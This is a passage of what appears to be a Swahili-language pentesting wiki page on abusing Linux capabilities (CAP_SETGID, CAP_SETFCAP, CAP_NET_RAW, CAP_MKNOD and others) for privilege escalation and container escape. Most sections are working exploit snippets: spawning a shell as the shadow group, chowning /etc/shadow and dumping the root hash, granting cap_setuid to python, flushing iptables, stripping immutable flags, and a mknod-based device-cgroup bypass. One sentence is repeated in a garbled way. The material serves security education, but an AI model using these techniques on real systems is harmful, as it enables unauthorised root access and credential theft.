find /etc -maxdepth 1 -perm /g=w -exec ls -lLd {} \; 2>/dev/null
#Find every file readable by a group in /etc with a maxpath of 1
find /etc -maxdepth 1 -perm /g=r -exec ls -lLd {} \; 2>/dev/null
```

Baada ya kupata faili unayoweza kutumia vibaya (kwa kuisoma au kuiandika) ili kuongeza marupurupu, unaweza **kupata ganda huku ukiiga utambulisho wa kikundi kinachokuvutia** kwa kutumia:

```python
import os
os.setgid(42)
os.system("/bin/bash")
```

Katika hali hii, utambulisho wa kikundi cha shadow uliigwa, kwa hivyo unaweza kusoma faili `/etc/shadow`:

```bash
cat /etc/shadow
```

### <span class="translation-source-anchor" id="combined-chain-cap_setgid--cap_chown"></span>Mnyororo wa pamoja: CAP_SETGID + CAP_CHOWN

Uwezo wote wawili unapopatikana katika programu saidizi moja, mnyororo unaoweza kutumika ni:

1. Badili EGID iwe `shadow` (au kikundi kingine chenye marupurupu).
2. Tumia `chown` kwenye `/etc/shadow` kuweka UID yako huku ukihifadhi kikundi `shadow`.
3. Soma heshi lengwa na uivunje/fanye pivot.

```python
import os

# Replace values with real IDs from `id` / `getent group shadow`
LAB_UID = 1000
SHADOW_GID = 42

os.setgid(SHADOW_GID)
os.chown("/etc/shadow", LAB_UID, SHADOW_GID)
os.system("grep '^root:' /etc/shadow > /tmp/root.hash")
```

Hii husaidia kuepuka kuhitaji root kamili moja kwa moja, na mara nyingi inatosha kufanya pivot kwa kutumia tena vitambulisho vya kuingia.

Ikiwa **docker** imesakinishwa, unaweza **kuiga utambulisho** wa **kikundi cha docker** na kukitumia vibaya ili kuwasiliana na [**soketi ya docker** na kuongeza marupurupu](#writable-docker-socket).

## CAP_SETFCAP

**Uwezo huu huruhusu mchakato kuweka uwezo kwenye faili**.<sup>[[14]](#references)</sup>

**Mfano wenye mfumo wa jozi**

Ikiwa python ina **uwezo** huu, unaweza kuutumia vibaya kwa urahisi sana ili kuongeza marupurupu hadi root:

```python:setcapability.py
import ctypes, sys

#Load needed library
#You can find which library you need to load checking the libraries of local setcap binary
# ldd /sbin/setcap
libcap = ctypes.cdll.LoadLibrary("libcap.so.2")

libcap.cap_from_text.argtypes = [ctypes.c_char_p]
libcap.cap_from_text.restype = ctypes.c_void_p
libcap.cap_set_file.argtypes = [ctypes.c_char_p,ctypes.c_void_p]

#Give setuid cap to the binary
cap = 'cap_setuid+ep'
path = sys.argv[1]
print(path)
cap_t = libcap.cap_from_text(cap)
status = libcap.cap_set_file(path,cap_t)

if(status == 0):
    print (cap + " was successfully added to " + path)
```

```bash
python setcapability.py /usr/bin/python2.7
```

> [!WARNING]
> Seti mpya ya uwezo wa faili iliyoandikwa huchukua nafasi ya seti ya awali; ikiwa programu saidizi itatekelezwa baadaye ikiwa na uwezo mpya pekee, huenda isiendelee kuwa na `CAP_SETFCAP` ya kusasisha faili nyingine.<sup>[[14]](#references)[[25]](#references)</sup>

Ukipata [uwezo wa SETUID](linux-capabilities.md#cap_setuid), unaweza kwenda kwenye sehemu yake ili kuona jinsi ya kuongeza marupurupu.

**Mfano wa mazingira (kutoka kwenye Docker)**

Seti ya kawaida ya uwezo wa Docker kama ilivyoandikwa kwenye nyaraka inajumuisha **CAP_SETFCAP**, lakini seti halisi hutegemea usanidi wa mazingira ya uendeshaji.<sup>[[19]](#references)</sup>
Unaweza kukagua uwezo wa mchakato kwa kutumia:

```bash
cat /proc/`pidof bash`/status | grep Cap
CapInh: 00000000a80425fb
CapPrm: 00000000a80425fb
CapEff: 00000000a80425fb
CapBnd: 00000000a80425fb
CapAmb: 0000000000000000

capsh --decode=00000000a80425fb
0x00000000a80425fb=cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
```

Uwezo huu huruhusu kuandika uwezo wa faili, lakini wenyewe hauipi mchakato wa sasa uwezo huo wala haupuuzi sheria za faili, seti ya uwezo wa juu na nafasi za majina zinazotumika faili inapotekelezwa.<sup>[[14]](#references)</sup>

```bash
getcap /usr/bin/gdb
/usr/bin/gdb = cap_sys_ptrace,cap_sys_admin+eip

setcap cap_sys_admin,cap_sys_ptrace+eip /usr/bin/gdb

/usr/bin/gdb
bash: /usr/bin/gdb: Operation not permitted
```

Uwezo unaoruhusiwa wa faili huzuiwa na seti ya uwezo wa juu ya mchakato, na biti ya ufanisi ya faili hudhibiti iwapo seti ya uwezo unaoruhusiwa ya faili itaongezwa kwenye seti ya ufanisi ya mchakato. Ndiyo maana kuongeza uwezo kwenye faili hakufanyi moja kwa moja kila uwezo ulioombwa uweze kutumika wakati wa utekelezaji.<sup>[[14]](#references)</sup>

## CAP_SYS_RAWIO

[**CAP_SYS_RAWIO**](https://man7.org/linux/man-pages/man7/capabilities.7.html) hutoa shughuli kadhaa nyeti, zikiwemo ufikiaji wa `/dev/mem`, `/dev/kmem` au `/proc/kcore`, na kurekebisha `mmap_min_addr`, ufikiaji wa miito ya mfumo `ioperm(2)` na `iopl(2)`, pamoja na amri mbalimbali za diski. `FIBMAP ioctl(2)` pia inaweza kuwezeshwa kupitia uwezo huu, jambo ambalo limesababisha matatizo [hapo awali](http://lkml.iu.edu/hypermail/linux/kernel/9907.0/0132.html). Kulingana na ukurasa wa mwongozo, hii pia humruhusu mwenye uwezo huo kutekeleza shughuli mbalimbali mahususi za kifaa kwenye vifaa vingine.<sup>[[14]](#references)</sup>

Hii inaweza kusaidia **kupandisha marupurupu** na **kutoroka kwenye Docker**.<sup>[[14]](#references)</sup>

Uwezo huu pekee hautoi kiolesura chenye manufaa. Ili kutoroka kwenye kontena, pia kunahitajika kifaa au rasilimali ya seva mwenyeji inayoweza kufikiwa, ruhusa za kifaa-cgroup na mfumo wa faili, pamoja na mbinu mahususi kwa maunzi na kernel. Sera kali za `/dev/mem`, kufungwa kwa kernel, uvirtualishaji, seccomp na LSM kwa kawaida huondoa njia za jumla. Kwanza hakiki uwezo na ufikiaji:

```bash
capsh --print | grep cap_sys_rawio
ls -l /dev/mem /dev/port 2>/dev/null
find /sys/bus/pci/devices -maxdepth 2 -name 'resource*' -ls 2>/dev/null
```

Ikiwa `/dev/mem` ndiyo kiolesura kilichoidhinishwa, maabara ya muda inaweza kuonyesha ufichuaji wa kumbukumbu ya nodi kuvuka mipaka kwa kusoma na kuhashi sehemu iliyochaguliwa kutoka kwenye ramani ya maunzi ya maabara hiyo:

```bash
approved_physical_address=<lab-provided-decimal-address>
approved_byte_count=<lab-provided-size>
dd if=/dev/mem of=/tmp/ht-rawio-proof.bin bs=1 \
  skip="${approved_physical_address}" count="${approved_byte_count}" status=none
wc -c /tmp/ht-rawio-proof.bin
sha256sum /tmp/ht-rawio-proof.bin
rm /tmp/ht-rawio-proof.bin
```

Usikisie sehemu hiyo: kusoma baadhi ya maeneo ya MMIO kunaweza kusababisha athari zisizotarajiwa, na anwani halali kwenye mfumo mmoja inaweza kudhibiti maunzi au kumbukumbu ya kernel kwenye mfumo mwingine. Marekebisho ya kumbukumbu ya kernel au udhibiti wa kifaa yanahitaji uthibitisho ulioidhinishwa na mahususi kwa jukwaa; hakuna mfano salama wa jumla wa kuandika moja kwa moja.

## CAP_KILL

**Uwezo huu hupita ukaguzi wa ruhusa wa kutuma ishara kwa michakato katika hali zilizoainishwa na kernel**.<sup>[[14]](#references)</sup>

**Mfano kwa kutumia binary**

Tuseme binary ya **`python`** ina uwezo huu. Ikiwa ungeweza **pia kurekebisha usanidi fulani wa huduma au soketi** (au faili yoyote ya usanidi inayohusiana na huduma), ungeweza kuipachika msimbo hasidi, kisha kuua mchakato unaohusiana na huduma hiyo na kusubiri faili mpya ya usanidi itekelezwe ikiwa na msimbo wako hasidi.

```python
#Use this python code to kill arbitrary processes
import os
import signal
pgid = os.getpgid(341)
os.killpg(pgid, signal.SIGKILL)
```

**Kupandisha marupurupu kwa kill**

Ikiwa una uwezo wa kutumia kill na kuna **programu ya Node inayoendeshwa kama root** (au kama mtumiaji mwingine), huenda ukaweza **kutuma** ishara ya **SIGUSR1** kwake na kuifanya **ifungue kitatuzi cha Node** ili uweze kuunganisha.

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```


{{#ref}}
../software-information/electron-cef-chromium-debugger-abuse.md
{{#endref}}


## CAP_NET_BIND_SERVICE

**Uwezo huu huruhusu kufunga milango ya Intaneti iliyo chini ya 1024.** Hautooi moja kwa moja uwezo mpana zaidi wa kupandisha marupurupu.<sup>[[14]](#references)</sup>

**Mfano kwa kutumia binary**

Ikiwa **`python`** ina uwezo huu, itaweza kusikiliza kwenye mlango wowote na hata kuunganisha kutoka humo hadi kwenye mlango mwingine wowote (baadhi ya huduma huhitaji miunganisho kutoka kwenye milango yenye marupurupu maalum).

{{#tabs}}
{{#tab name="Listen"}}

```python
import socket
s=socket.socket()
s.bind(('0.0.0.0', 80))
s.listen(1)
conn, addr = s.accept()
while True:
        output = connection.recv(1024).strip();
        print(output)
```

{{#endtab}}

{{#tab name="Connect"}}

```python
import socket
s=socket.socket()
s.bind(('0.0.0.0',500))
s.connect(('10.10.10.10',500))
```

{{#endtab}}
{{#endtabs}}

## CAP_NET_RAW

[**CAP_NET_RAW**](https://man7.org/linux/man-pages/man7/capabilities.7.html) huruhusu michakato **kuunda soketi za RAW na PACKET**, na hivyo kuiwezesha kutengeneza na kutuma pakiti holela za mtandao. Hili linaweza kusababisha hatari za usalama katika mazingira ya makontena, kama vile kughushi pakiti, kuingiza trafiki na kukwepa vidhibiti vya ufikiaji wa mtandao. Watu hasidi wanaweza kutumia hili kuingilia uelekezaji wa makontena au kuhatarisha usalama wa mtandao wa seva mwenyeji, hasa bila ulinzi wa kutosha wa ngome ya moto. Zaidi ya hayo, **CAP_NET_RAW** huwezesha shughuli kama vile ping kupitia maombi ghafi ya ICMP.<sup>[[14]](#references)</sup>

**Hii inaweza kuwezesha kunasa pakiti kwa kutumia kiolesura kinachofaa cha soketi.** Hautooi moja kwa moja uwezo mpana zaidi wa kupandisha marupurupu.<sup>[[14]](#references)</sup>

Kwa njia ya kufichua vitambulisho, hakiki pia kwamba akaunti ya sasa inaweza kutekeleza zana ya kunasa iliyo na uwezo unaotumika, kwamba trafiki husika hupitia kiolesura kinachoonekana katika nafasi yake ya majina ya mtandao, na kwamba taarifa za uthibitishaji hutumwa bila usimbaji fiche. Kwa mfano, vitambulisho vya HTTP Basic vinavyotumwa kupitia HTTP isiyosimbwa fiche vinaweza kuonekana kwenye loopback ikiwa zana ya kunasa inaweza kufikia kiolesura hicho. Kubadilisha akaunti pia kunahitaji kitambulisho kilichonaswa kifanye kazi kwa utambulisho mwingine; uwezo wa faili au ombi la kuingia linaloonekana pekee havithibitishi kuwa nenosiri limetumika tena.

Kwenye mashine mwenyeji isiyotumia waya, zana ya ukaguzi wa WPS inayoweza kutekelezwa kama vile `reaver` yenye `CAP_NET_RAW` inayotumika, pamoja na AP na kiolesura cha hali ya ufuatiliaji kinachoonekana kupitia `iw dev`, ni kidokezo kingine cha ukaguzi. Huu **sio** uthibitisho wa uwezekano wa kupandisha mamlaka: AP lazima iweke wazi uthibitishaji wa PIN ya WPS bila kufungia kwa ufanisi, iweze kufikiwa kutoka kwenye kiolesura kisichotumia waya, na ifichue PSK; mamlaka ya mwenyeji hubadilika tu ikiwa PSK hiyo inatumiwa tena kwa akaunti. Uhesabuji fiche unapaswa kuripoti hali na uwezo wa kiolesura, si kutuma vihisishi au kujaribu PIN. Tazama [CERT/CC VU#723755](https://www.kb.cert.org/vuls/id/723755) kuhusu udhaifu wa PIN ya WPS na [nyaraka za mradi wa Reaver](https://github.com/shift/reaver-wps) kuhusu jinsi zana hiyo inavyofanya kazi.

**Mfano wenye programu ya utekelezaji**

Ikiwa programu ya utekelezaji **`tcpdump`** ina uwezo huu, utaweza kuitumia kunasa taarifa za mtandao.

```bash
getcap -r / 2>/dev/null
/usr/sbin/tcpdump = cap_net_raw+ep
```

Ikiwa **mazingira** yanatoa uwezo huu, **`tcpdump`** inaweza pia kuutumia kunasa trafiki.<sup>[[14]](#references)</sup>

**Mfano wa pili wenye programu ya utekelezaji**

Mfano ufuatao ni msimbo wa **`python2`** unaoweza kusaidia kunasa trafiki ya kiolesura cha "**lo**" (**mwenyeji wa ndani**). Msimbo huu umetoka kwenye maabara ya "_Misingi: CAP-NET_BIND + NET_RAW_" kutoka [https://attackdefense.pentesteracademy.com/](https://attackdefense.pentesteracademy.com).<sup>[[1]](#references)</sup>

```python
import socket
import struct

flags=["NS","CWR","ECE","URG","ACK","PSH","RST","SYN","FIN"]

def getFlag(flag_value):
    flag=""
    for i in xrange(8,-1,-1):
        if( flag_value & 1 <<i ):
            flag= flag + flags[8-i] + ","
    return flag[:-1]

s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))
s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 2**30)
s.bind(("lo",0x0003))

flag=""
count=0
while True:
    frame=s.recv(4096)
    ip_header=struct.unpack("!BBHHHBBH4s4s",frame[14:34])
    proto=ip_header[6]
    ip_header_size = (ip_header[0] & 0b1111) * 4
    if(proto==6):
        protocol="TCP"
        tcp_header_packed = frame[ 14 + ip_header_size : 34 + ip_header_size]
        tcp_header = struct.unpack("!HHLLHHHH", tcp_header_packed)
        dst_port=tcp_header[0]
        src_port=tcp_header[1]
        flag=" FLAGS: "+getFlag(tcp_header[4])

    elif(proto==17):
        protocol="UDP"
        udp_header_packed_ports = frame[ 14 + ip_header_size : 18 + ip_header_size]
        udp_header_ports=struct.unpack("!HH",udp_header_packed_ports)
        dst_port=udp_header[0]
        src_port=udp_header[1]

    if (proto == 17 or proto == 6):
        print("Packet: " + str(count) + " Protocol: " + protocol + " Destination Port: " + str(dst_port) + " Source Port: " + str(src_port) + flag)
        count=count+1
```

## CAP_NET_ADMIN + CAP_NET_RAW

[**CAP_NET_ADMIN**](https://man7.org/linux/man-pages/man7/capabilities.7.html) humpa mwenye uwezo huo mamlaka ya **kubadilisha usanidi wa mtandao**, ikiwemo mipangilio ya ngome, majedwali ya uelekezaji, ruhusa za soketi na mipangilio ya kiolesura cha mtandao katika nafasi ya majina ya mtandao ya sasa. Inaweza pia kuwezesha hali ya upokeaji wa pakiti zote kwenye kiolesura katika nafasi hiyo ya majina; hii inaweza kufichua trafiki inayoletwa kwenye kiolesura hicho, lakini yenyewe hairuhusu kunasa trafiki ya violesura holela katika nafasi nyingine za majina za mtandao.<sup>[[14]](#references)</sup>

Shughuli hizi huathiri **nafasi ya majina ya mtandao ya sasa** ya mchakato. Udhibiti wa hali ya mtandao wa mwenyeji unahitaji `--network=host`, Kubernetes `hostNetwork: true`, au mbinu tofauti ya kuingia kwenye nafasi ya majina. `CAP_NET_RAW` peke yake si ganda la jumla la mwenyeji, lakini imetumika katika njia ya kutoroka iliyorekodiwa na mahususi kwa itifaki: mlolongo wa kihistoria wa GCE uliunganisha root, nafasi ya majina ya mtandao ya mwenyeji, na njia ya kutoroka mahususi kwa itifaki: mlolongo wa kihistoria wa GCE uliunganisha root, nafasi ya majina ya mtandao ya mwenyeji, `CAP_NET_ADMIN`, `CAP_NET_RAW`, trafiki ya metadata isiyosimbwa kwa njia fiche, na ombi la wakala wa mgeni lililoweza kutumiwa katika shindano la muda ili kuingiza ufunguo wa SSH. Tazama [GCP - Kutoroka Docker kupitia Mtandao](https://cloud.hacktricks.wiki/en/pentesting-cloud/gcp-security/gcp-privilege-escalation/gcp-network-docker-escape.html) ili kupata mahitaji yote ya awali na tahadhari kuhusu metadata ya kisasa ya HTTPS.

**Mfano wenye programu ya utekelezaji**

Tuseme kwamba **programu ya utekelezaji ya python** ina uwezo huu.

```python
#Dump iptables filter table rules
import iptc
import pprint
json=iptc.easy.dump_table('filter',ipv6=False)
pprint.pprint(json)

#Flush iptables filter table
import iptc
iptc.easy.flush_table('filter')
```

## CAP_LINUX_IMMUTABLE

**Uwezo huu huruhusu kubadilisha alama za inode kama vile alama ya kutobadilika na ya kuongezea pekee.** Haupanui moja kwa moja mamlaka kwa upana zaidi.<sup>[[14]](#references)</sup>

**Mfano wenye programu ya utekelezaji**

Ukigundua kuwa faili haiwezi kubadilishwa na python ina uwezo huu, unaweza **kuondoa sifa ya kutobadilika na kufanya faili iweze kubadilishwa:**

```python
#Check that the file is imutable
lsattr file.sh
----i---------e--- backup.sh
```

```python
# Python code to remove the immutable flag and allow modifications
import fcntl
import os
import struct

FS_IMMUTABLE_FL = 0x00000010
FS_IOC_GETFLAGS = 0x80086601
FS_IOC_SETFLAGS = 0x40086602

fd = os.open('/path/to/file.sh', os.O_RDONLY)
flags = struct.unpack('i', fcntl.ioctl(fd, FS_IOC_GETFLAGS, struct.pack('i', 0)))[0]
fcntl.ioctl(fd, FS_IOC_SETFLAGS, struct.pack('i', flags & ~FS_IMMUTABLE_FL))
os.close(fd)

with open('/path/to/file.sh', 'a') as f:
    f.write('New content for the file\n')
```

Operesheni za `FS_IOC_GETFLAGS` na `FS_IOC_SETFLAGS` husoma na kusasisha alama za inode; `FS_IMMUTABLE_FL` ndiyo alama ya kutobadilika inayofutwa na mfano huu.<sup>[[27]](#references)</sup>

> [!TIP]
> Kumbuka kwamba kwa kawaida sifa hii ya kutobadilika huwekwa na kuondolewa kwa kutumia:
>
> ```bash
> sudo chattr +i file.txt
> sudo chattr -i file.txt
> ```

## CAP_SYS_CHROOT

[**CAP_SYS_CHROOT**](https://man7.org/linux/man-pages/man7/capabilities.7.html) huruhusu kutekeleza mwito wa mfumo wa `chroot(2)`, ambao unaweza kuruhusu kutoka kwenye jela ya `chroot(2)` iliyoundwa kwa udhaifu kwa kutumia mbinu zinazojulikana.<sup>[[11]](#references)[[14]](#references)</sup>

Huu ni **uwezo wa kutoka kwenye jela ya chroot, si njia ya kujitegemea ya kutoroka kutoka kontena hadi kwenye seva pangishi**. Haufichui mfumo wa faili wa seva pangishi wala kupita ruhusa zake. Ikiwa mzizi wa seva pangishi tayari umewekwa au unaweza kufikiwa kupitia `/proc/<pid>/root`, `chroot()` hufanya tu mti huo uliopo kuwa mzizi wa njia za mchakato. Kando na hilo, kubadilisha nafasi za majina za mount kwa kutumia `setns(2)` kunahitaji `CAP_SYS_CHROOT` na `CAP_SYS_ADMIN` katika nafasi ya majina ya mtumiaji ya mchakato unaopiga mwito, pamoja na `CAP_SYS_ADMIN` katika nafasi ya majina ya mtumiaji inayomiliki nafasi ya majina ya mount lengwa.<sup>[[14]](#references)</sup>

- [Jinsi ya kutoka kwenye suluhisho mbalimbali za chroot](https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf).<sup>[[11]](#references)</sup>
- [chw00t: zana ya kutoka kwenye chroot](https://github.com/earthquake/chw00t/)

## CAP_SYS_BOOT

[**CAP_SYS_BOOT**](https://man7.org/linux/man-pages/man7/capabilities.7.html) huruhusu kutekeleza mwito wa mfumo wa `reboot(2)` ili kuwasha upya mfumo, ikijumuisha amri kama vile `LINUX_REBOOT_CMD_RESTART2`; pia huruhusu `kexec_load(2)` na, kuanzia Linux 3.17, `kexec_file_load(2)` kupakia kerneli mpya au za kuanguka zilizotiwa saini, mtawalia.<sup>[[14]](#references)</sup>

Ndani ya nafasi ya majina ya PID ya faragha, ombi linaloungwa mkono la `reboot()` husitisha mchakato wa init wa nafasi hiyo ya majina badala ya kuwasha upya seva pangishi. Kwa hiyo, athari ya kuwasha upya seva pangishi huhitaji nafasi ya majina ya PID ya awali, kwa kawaida kupitia kushiriki PID ya seva pangishi. Utekaji nyara unaotegemea kexec pia huhitaji picha inayooana, mwito wa mfumo unaopatikana, na sera za lockdown na sahihi zinazoruhusu. Usianzishe mojawapo ya shughuli hizi kwenye seva pangishi inayoshirikiwa ili kuthibitisha uwezo huo:

```bash
capsh --print | grep cap_sys_boot
readlink /proc/self/ns/pid /proc/1/ns/pid
command -v kexec 2>/dev/null
cat /sys/kernel/security/lockdown 2>/dev/null
```

## CAP_SYSLOG

[**CAP_SYSLOG**](https://man7.org/linux/man-pages/man7/capabilities.7.html) ilitenganishwa na **CAP_SYS_ADMIN** pana zaidi katika Linux 2.6.37, ili kutoa mahususi uwezo wa kutumia mwito wa `syslog(2)`. Uwezo huu huruhusu kuona anwani za kernel kupitia `/proc` na violesura vinavyofanana wakati mpangilio wa `kptr_restrict` ni 1; mpangilio huu hudhibiti kufichuliwa kwa anwani za kernel. Tangu Linux 2.6.39, thamani chaguomsingi ya `kptr_restrict` ni 0, kumaanisha kwamba anwani za kernel hufichuliwa, ingawa usambazaji mwingi huweka thamani hii kuwa 1 (huficha anwani isipokuwa kwa uid 0) au 2 (huficha anwani kila wakati) kwa sababu za usalama.<sup>[[14]](#references)</sup>

Zaidi ya hayo, **CAP_SYSLOG** huruhusu kufikia matokeo ya `dmesg` wakati `dmesg_restrict` imewekwa kuwa 1. Licha ya mabadiliko haya, **CAP_SYS_ADMIN** bado ina uwezo wa kutekeleza shughuli za `syslog` kutokana na mifano ya kihistoria.<sup>[[14]](#references)</sup>

## CAP_MKNOD

[**CAP_MKNOD**](https://man7.org/linux/man-pages/man7/capabilities.7.html) hupanua utendaji wa mwito wa mfumo wa `mknod` zaidi ya kuunda faili za kawaida, FIFO (mabomba yenye majina), au soketi za kikoa cha UNIX. Hasa, huruhusu kuunda faili maalum, zikiwemo:<sup>[[14]](#references)</sup>

- **S_IFCHR**: Faili maalum za herufi, ambazo ni vifaa kama vile vituo.
- **S_IFBLK**: Faili maalum za vitalu, ambazo ni vifaa kama vile diski.

Uwezo huu ni muhimu kwa michakato inayohitaji kuunda faili za vifaa, zikiwemo vifaa vya herufi au vitalu.<sup>[[14]](#references)</sup>

Umejumuishwa kwenye seti chaguomsingi ya uwezo wa Docker iliyoandikwa; thibitisha usanidi halisi wa runtime badala ya kudhani kwamba kila uwekaji unatumia chaguomsingi sawa ([Orodha chaguomsingi ya uwezo ya Moby](https://github.com/moby/moby/blob/master/oci/caps/defaults.go#L6-L19)).<sup>[[19]](#references)</sup>

Kwa kutoroka kutoka kwenye kontena, `CAP_MKNOD` inaweza kuunda kishikio kinachokosekana cha kifaa halisi cha seva pangishi, lakini **hai** undi kifaa chenyewe na **hai** piti kizuizi cha kifaa cha cgroup. Mlolongo kamili unahitaji:

1. `CAP_MKNOD` inayotumika katika nafasi ya majina ya mtumiaji ya awali, kwa sababu uundaji wa vifaa hauwekewi nafasi ya majina.
2. Aina sahihi ya kifaa cha block au herufi, pamoja na nambari zake kuu/ndogo za kifaa halisi cha mwenyeji.
3. Ruhusa ya device-cgroup ya kufungua kifaa hicho.
4. Kisomaji kinachooana na mfumo wa faili, au `CAP_SYS_ADMIN` ili kupachika mfumo wa faili wa block.
5. Ruhusa za mfumo wa faili na LSM za kuunda na kutumia nodi.

Kwa kifaa cha block cha maabara cha familia ya ext ambacho nambari zake halisi kuu/ndogo ni `252:1`, uthibitishaji wa kusoma pekee ni:

```bash
mknod /dev/ht-node-root b 252 1
ls -l /dev/ht-node-root
debugfs -R 'cat /etc/hostname' /dev/ht-node-root
rm /dev/ht-node-root
```

Badilisha nambari hizo kwa zile zinazoripotiwa na `/sys/class/block/<device>/dev`. Ikiwa kuunda nodi kunafaulu lakini kuifungua kunarudisha `Operation not permitted`, device cgroup bado inazuia ufikiaji. Haya ndiyo matokeo ya kawaida katika kontena ambalo lina `CAP_MKNOD` ya msingi ya Docker pekee, bila ruhusa ya wazi ya kifaa.

Pia kuna mbinu tofauti ya **kupandisha marupurupu ya ndani kwa kutumia nafasi mbili za kujipenyeza** ambayo haipaswi kuchanganywa na ufikiaji wa moja kwa moja wa kifaa kutoka kwenye kontena. Mchakato wa root ndani ya kontena linaloshiriki nafasi ya awali ya mtumiaji unaweza kuunda nodi ya kifaa cha block, huku ganda lisilo na marupurupu kwenye mwenyeji lenye UID inayolingana likifungua nodi hiyo kupitia `/proc/<container-pid>/root`. Kufungua huko hutathminiwa katika cgroup ya ganda la mwenyeji, kwa hiyo kizuizi cha device-cgroup cha kontena hakiilindi tena kifaa.<sup>[[7]](#references)</sup>

Ndani ya kontena, unda nodi na uache mchakato ukiendelea kufanya kazi kama UID ya nafasi iliyopo ya kujipenyeza kwenye mwenyeji:

```bash
host_uid=1000 # Replace with the UID of the existing unprivileged host shell.
mknod /dev/ht-node-root b 252 1 # Replace with the real host device numbers.
chown "$host_uid" /dev/ht-node-root
chmod 600 /dev/ht-node-root
bridge_user=$(getent passwd "$host_uid" | cut -d: -f1)
if [ -z "$bridge_user" ]; then
  useradd -u "$host_uid" -M htbridge
  bridge_user=htbridge
fi
su -s /bin/sh "$bridge_user" -c 'sleep 600'
```

Kutoka kwenye ganda lililopo la mwenyeji lenye UID hiyo, tambua PID ya mwenyeji ya mchakato wa kontena uliolala na utumie mzizi wake wa procfs kama njia ya kufikia kifaa:

```bash
container_pid=<host-pid-of-the-matching-uid-process>
stat "/proc/${container_pid}/root/dev/ht-node-root"
debugfs -R 'cat /etc/hostname' "/proc/${container_pid}/root/dev/ht-node-root"
```

Msururu huu unahitaji nafasi zote mbili za kujipenyeza, nafasi ya mtumiaji yenye ulinganifu wa utambulisho au inayoshirikiwa, ruhusa ya kupitia `/proc/<pid>/root` lengwa, kifaa halisi chenye nambari sahihi kuu/ndogo, na cgroup ya nje inayoruhusu kufunguliwa. `hidepid`, sheria za ufikiaji wa ptrace, LSM, kutooana kwa mfumo wa faili, au ulinganifu upya wa nafasi ya mtumiaji vinaweza kuvunja mbinu hii. Mbinu hii ya kihistoria ni muhimu hasa kwa sababu inaeleza jinsi `/proc/<pid>/root` inavyoweza kukwepa kizuizi cha device-cgroup cha *kontena* ; haimaanishi kwamba `CAP_MKNOD` pekee inaweza kutoroka kutoka kwenye kontena lililotengwa kwa njia ya kawaida.<sup>[[7]](#references)</sup>

### CAP_SETPCAP

Katika kokwa za sasa za Linux zenye uwezo wa faili, **`CAP_SETPCAP`** huruhusu thread kuongeza uwezo kutoka kwenye seti yake ya bounding kwenye seti yake ya inheritable, kuondoa uwezo kwenye seti yake ya bounding, na kubadilisha securebits zake. Hairuhusu mchakato kutoa uwezo kiholela kwa mchakato mwingine; tabia hiyo hutumika tu kwa kokwa za kabla ya 2.6.25 zisizotumia uwezo wa faili.<sup>[[14]](#references)</sup>

Simu ya mfumo ya `capset()` inaweza kurekebisha seti za thread yenyewe za effective, permitted, na inheritable, lakini seti mpya ya permitted haiwezi kuwa na uwezo nje ya seti ya permitted iliyopo na masasisho ya inheritable hubaki chini ya vikwazo vya kokwa.<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [AttackDefense (Pentester Academy) - maabara za kupandisha marupurupu kwa uwezo wa Linux](https://attackdefense.pentesteracademy.com)
- [2] [Hacker's Grimoire - Kupandisha Marupurupu kwenye Linux](https://vulp3cula.gitbook.io/hackers-grimoire/post-exploitation/privesc-linux)
- [3] [Misingi ya Kontena za Linux: Uwezo](https://www.schutzwerk.com/en/43/posts/linux_container_capabilities/)
- [4] [Misingi 101 ya uwezo wa Linux](https://linux-audit.com/linux-capabilities-101/)
- [5] [Kunufaika na Uwezo wa Linux](https://www.linuxjournal.com/article/5737)
- [6] [Uwezo wa Kupindukia](https://0xn3va.gitbook.io/cheat-sheets/container/escaping/excessive-capabilities#cap_sys_module)
- [7] [Matumizi Mabaya ya Ufikiaji wa Kuweka Mount Namespace kupitia /proc/pid/root](https://labs.reversec.com/posts/2020/06/abusing-access-to-mount-namespaces-through-procpidroot)
- [8] [Uwezo wa Linux: Kwa Nini Upo na Jinsi Unavyofanya Kazi](https://blog.container-solutions.com/linux-capabilities-why-they-exist-and-how-they-work)
- [9] [Kuelewa Uwezo katika Linux](https://blog.ploetzli.ch/2014/understanding-linux-capabilities/)
- [10] [PoC ya kukwepa seccomp ikiwa ptrace imeruhusiwa](https://gist.github.com/thejh/8346f47e359adecd1d53)
- [11] [Jinsi ya kujinasua kutoka kwa suluhisho mbalimbali za chroot](https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf)
- [12] [shocker.c - unyonyaji wa awali wa CAP_DAC_READ_SEARCH wa kuvunja mipaka ya Docker, ulioandikwa na Sebastian Krahmer](http://stealth.openwall.net/xSports/shocker.c)
- [13] [Docker breakout exploit analysis](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3)
- [14] [capabilities(7) - ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [15] [proc_pid_status(5) - ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man5/proc_pid_status.5.html)
- [16] [pam_cap(8) - ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man8/pam_cap.8.html)
- [17] [capability.conf(5) - ukurasa wa mwongozo wa Ubuntu](https://manpages.ubuntu.com/manpages/bionic/man5/capability.conf.5.html)
- [18] [systemd.exec(5) - ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man5/systemd.exec.5.html)
- [19] [Kuendesha kontena - Hati za Docker](https://docs.docker.com/engine/containers/run/)
- [20] [docker container run - Docker Docs](https://docs.docker.com/reference/cli/docker/container/run)
- [21] [cap_text_formats(7) - ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man7/cap_text_formats.7.html)
- [22] [getpcaps(8) - ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man8/getpcaps.8.html)
